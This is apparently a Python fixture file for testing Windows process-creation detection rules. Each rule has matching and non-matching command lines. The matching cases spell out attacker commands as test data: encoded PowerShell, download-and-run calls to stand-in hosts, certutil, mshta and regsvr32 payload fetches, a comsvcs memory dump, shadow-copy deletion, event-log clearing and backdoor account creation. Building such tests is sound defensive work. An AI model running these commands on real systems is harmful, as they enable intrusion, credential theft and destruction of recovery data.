"""Fixture specs: Windows process-creation rules."""
from ..builders import CMD, EXPLORER, POWERSHELL, wproc

B64A = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
B64B = "JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtAA=="
WORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
EXCEL = r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"
OUTLOOK = r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"
PPT = r"C:\Program Files\Microsoft Office\root\Office16\POWERPNT.EXE"
S32 = r"C:\Windows\System32"

SPECS = {
    "win_proc_powershell_encoded_command": {
        "pos": [
            wproc(POWERSHELL, f"powershell.exe -NoP -NonI -W Hidden -Enc {B64A}", parent=CMD),
            wproc(r"C:\Program Files\PowerShell\7\pwsh.exe", f"pwsh.exe -ec {B64B}", parent=WORD),
            wproc(POWERSHELL, f"PowerShell.EXE -ExecutionPolicy Bypass -EncodedCommand {B64A}", parent=S32 + r"\wscript.exe"),
            wproc(POWERSHELL, f"powershell -e {B64B}", parent=EXPLORER),
        ],
        "neg": [
            wproc(POWERSHELL, r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\scripts\backup.ps1"),
            wproc(POWERSHELL, 'powershell.exe -Command "Get-Process | Where-Object CPU -gt 10"'),
            wproc(POWERSHELL, f"powershell.exe -NoProfile -EncodedCommand {B64A}", parent=r"C:\Windows\CCM\CcmExec.exe"),
            wproc(POWERSHELL, "powershell.exe -enc abc", parent=CMD),
            wproc(r"C:\Windows\System32\notepad.exe", r"notepad.exe C:\notes\encoded.txt"),
            wproc(POWERSHELL, f"powershell.exe -e {B64B}", parent=r"C:\Program Files\Microsoft Intune Management Extension\AgentExecutor.exe"),
        ],
    },
    "win_proc_office_spawns_script_host": {
        "pos": [
            wproc(CMD, r"cmd.exe /c powershell -w hidden -c iex(iwr http://10.9.8.7/p)", parent=WORD),
            wproc(S32 + r"\mshta.exe", "mshta.exe http://198.51.100.9/doc.hta", parent=EXCEL),
            wproc(S32 + r"\wscript.exe", r"wscript.exe C:\Users\alice\AppData\Local\Temp\inv.vbs", parent=OUTLOOK),
            wproc(S32 + r"\regsvr32.exe", r"regsvr32.exe /s C:\Users\Public\x.dll", parent=PPT),
            wproc(POWERSHELL, "powershell.exe -nop -c whoami", parent=r"C:\Program Files\Microsoft Office\root\Office16\MSPUB.EXE"),
        ],
        "neg": [
            wproc(r"C:\Windows\splwow64.exe", "splwow64.exe 12288", parent=WORD),
            wproc(WORD, r"WINWORD.EXE /n C:\Users\bob\Documents\q1.docx", parent=EXPLORER),
            wproc(r"C:\Program Files\Microsoft Office\root\Office16\ai.exe", "ai.exe -Embedding", parent=WORD),
            wproc(r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "msedge.exe https://intranet.corp/policy", parent=OUTLOOK),
            wproc(CMD, "cmd.exe /c dir", parent=EXPLORER),
            wproc(r"C:\Windows\System32\WerFault.exe", "WerFault.exe -u -p 4120 -s 1560", parent=EXCEL),
        ],
    },
    "win_proc_certutil_url_download": {
        "pos": [
            wproc(S32 + r"\certutil.exe", r"certutil.exe -urlcache -split -f http://10.0.0.5/a.exe C:\Users\Public\a.exe", parent=CMD),
            wproc(S32 + r"\certutil.exe", r"certutil -verifyctl -f -split https://cdn.bad.example/payload.bin", parent=CMD),
            wproc(r"C:\Users\Public\cu.exe", r"cu.exe /urlcache /f http://203.0.113.20/s.dll s.dll", parent=CMD, orig="CertUtil.exe"),
        ],
        "neg": [
            wproc(S32 + r"\certutil.exe", r"certutil -hashfile C:\iso\win11.iso SHA256", parent=CMD),
            wproc(S32 + r"\certutil.exe", r"certutil -dump C:\certs\corp-root.cer", parent=CMD),
            wproc(S32 + r"\certutil.exe", r"certutil -urlcache * delete", parent=CMD),
            wproc(S32 + r"\certutil.exe", "certutil -store my", parent=CMD),
            wproc(S32 + r"\curl.exe", "curl.exe https://example.com -o out.html", parent=CMD),
        ],
    },
    "win_proc_mshta_remote_or_inline_script": {
        "pos": [
            wproc(S32 + r"\mshta.exe", "mshta.exe http://198.51.100.9/update.hta", parent=CMD),
            wproc(S32 + r"\mshta.exe", 'mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""calc.exe"",0:close")', parent=CMD),
            wproc(S32 + r"\mshta.exe", 'mshta.exe javascript:a=GetObject("script:https://bad.example/x.sct").Exec();close()', parent=EXPLORER),
            wproc(r"C:\Users\Public\m.exe", "m.exe https://bad.example/z.hta", parent=CMD, orig="MSHTA.EXE"),
            wproc(S32 + r"\mshta.exe", r'"C:\Windows\System32\mshta.exe" "C:\Users\bob\AppData\Local\Microsoft\Windows\Temporary Internet Files\Content.IE5\S97WTYG7\update.hta"', parent=r"C:\Program Files\Internet Explorer\iexplore.exe"),
        ],
        "neg": [
            wproc(S32 + r"\mshta.exe", r'mshta.exe "C:\Program Files\VendorApp\help.hta"', parent=EXPLORER),
            wproc(S32 + r"\mshta.exe", r'"C:\Windows\System32\mshta.exe" C:\ProgramData\Corp\launcher.hta', parent=EXPLORER),
            wproc(S32 + r"\notepad.exe", "notepad.exe C:\\docs\\mshta-notes.txt", parent=EXPLORER),
        ],
    },
    "win_proc_regsvr32_remote_scriptlet": {
        "pos": [
            wproc(S32 + r"\regsvr32.exe", "regsvr32 /s /n /u /i:http://10.1.1.1/x.sct scrobj.dll", parent=CMD),
            wproc(S32 + r"\regsvr32.exe", r"regsvr32.exe /s /u /i:\\10.1.1.1\share\x.sct scrobj.dll", parent=CMD),
            wproc(S32 + r"\regsvr32.exe", "regsvr32.exe /i:https://bad.example/a.sct /s", parent=WORD),
        ],
        "neg": [
            wproc(S32 + r"\regsvr32.exe", r'regsvr32.exe /s "C:\Program Files\Foo\foo.dll"', parent=EXPLORER),
            wproc(S32 + r"\regsvr32.exe", r"regsvr32 /u /s C:\Windows\System32\vbscript.dll", parent=CMD),
            wproc(S32 + r"\regsvr32.exe", "regsvr32.exe /s mscomctl.ocx", parent=CMD),
        ],
    },
    "win_proc_comsvcs_minidump": {
        "pos": [
            wproc(S32 + r"\rundll32.exe", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Windows\Temp\x.dmp full", parent=CMD),
            wproc(S32 + r"\rundll32.exe", r"rundll32 comsvcs.dll #24 624 c:\temp\l.dmp full", parent=CMD),
            wproc(S32 + r"\rundll32.exe", r'"C:\Windows\System32\rundll32.exe" C:\windows\system32\comsvcs.dll,#24 612 C:\Users\Public\a.bin full', parent=POWERSHELL),
        ],
        "neg": [
            wproc(S32 + r"\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", parent=EXPLORER),
            wproc(S32 + r"\rundll32.exe", r"rundll32.exe printui.dll,PrintUIEntry /in /n\\srv\printer1", parent=EXPLORER),
            wproc(S32 + r"\rundll32.exe", "rundll32.exe url.dll,FileProtocolHandler https://example.com", parent=EXPLORER),
        ],
    },
    "win_proc_schtasks_create_suspicious_action": {
        "pos": [
            wproc(S32 + r"\schtasks.exe", 'schtasks /create /tn Updater /tr "powershell -w hidden -c iex(gc C:\\x.ps1)" /sc minute /mo 5 /ru SYSTEM', parent=CMD),
            wproc(S32 + r"\schtasks.exe", r"schtasks /create /sc onlogon /tn Helper /tr C:\Users\Public\a.exe", parent=CMD),
            wproc(S32 + r"\schtasks.exe", r'schtasks.exe /Create /F /TN "\Microsoft\Windows\Maint" /TR "C:\ProgramData\x.bat" /SC DAILY', parent=POWERSHELL),
        ],
        "neg": [
            wproc(S32 + r"\schtasks.exe", "schtasks /query /fo LIST /v", parent=CMD),
            wproc(S32 + r"\schtasks.exe", r'schtasks /create /tn Backup /tr "C:\Program Files\Veeam\backup.exe" /sc daily', parent=CMD),
            wproc(S32 + r"\schtasks.exe", "schtasks /delete /tn OldJob /f", parent=CMD),
            wproc(S32 + r"\schtasks.exe", "schtasks /run /tn Backup", parent=CMD),
        ],
    },
    "win_proc_inhibit_system_recovery": {
        "pos": [
            wproc(S32 + r"\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", parent=CMD),
            wproc(S32 + r"\wbem\WMIC.exe", "wmic shadowcopy delete", parent=CMD),
            wproc(S32 + r"\bcdedit.exe", "bcdedit /set {default} recoveryenabled no", parent=CMD),
            wproc(S32 + r"\wbadmin.exe", "wbadmin delete catalog -quiet", parent=CMD),
            wproc(S32 + r"\bcdedit.exe", "bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures", parent=POWERSHELL),
        ],
        "neg": [
            wproc(S32 + r"\vssadmin.exe", "vssadmin list shadows", parent=CMD),
            wproc(S32 + r"\vssadmin.exe", "vssadmin create shadow /for=C:", parent=CMD),
            wproc(S32 + r"\wbem\WMIC.exe", "wmic logicaldisk get size,freespace,caption", parent=CMD),
            wproc(S32 + r"\bcdedit.exe", "bcdedit /enum", parent=CMD),
            wproc(S32 + r"\wbadmin.exe", "wbadmin start backup -backupTarget:E: -include:C: -quiet", parent=CMD),
        ],
    },
    "win_proc_event_log_clearing": {
        "pos": [
            wproc(S32 + r"\wevtutil.exe", "wevtutil.exe cl Security", parent=CMD),
            wproc(S32 + r"\wevtutil.exe", "wevtutil cl System", parent=POWERSHELL),
            wproc(POWERSHELL, "powershell.exe -c Clear-EventLog -LogName Application", parent=CMD),
            wproc(S32 + r"\wevtutil.exe", "wevtutil clear-log Microsoft-Windows-Sysmon/Operational", parent=CMD),
        ],
        "neg": [
            wproc(S32 + r"\wevtutil.exe", "wevtutil qe Security /c:5 /rd:true /f:text", parent=CMD),
            wproc(S32 + r"\wevtutil.exe", "wevtutil el", parent=CMD),
            wproc(S32 + r"\wevtutil.exe", r"wevtutil epl Security C:\bk\sec.evtx", parent=CMD),
            wproc(POWERSHELL, "powershell.exe -c Get-EventLog -LogName System -Newest 5", parent=CMD),
        ],
    },
    "win_proc_net_user_add": {
        "pos": [
            wproc(S32 + r"\net.exe", "net user support$ P@ssw0rd1! /add", parent=CMD),
            wproc(S32 + r"\net1.exe", "net1 user hacker Pa55 /ADD", parent=CMD),
            wproc(S32 + r"\net.exe", "net.exe user svc_backup * /add /y", parent=POWERSHELL),
            wproc(S32 + r"\net1.exe", r"C:\Windows\system32\net1 user admin2 Passw0rd /add", parent=S32 + r"\net.exe"),
        ],
        "neg": [
            wproc(S32 + r"\net.exe", "net user", parent=CMD),
            wproc(S32 + r"\net.exe", "net user alice /domain", parent=CMD),
            wproc(S32 + r"\net.exe", "net localgroup administrators", parent=CMD),
            wproc(S32 + r"\net.exe", r"net use Z: \\fileserver\share", parent=CMD),
            wproc(S32 + r"\net.exe", "net user guest /active:no", parent=CMD),
        ],
    },
}
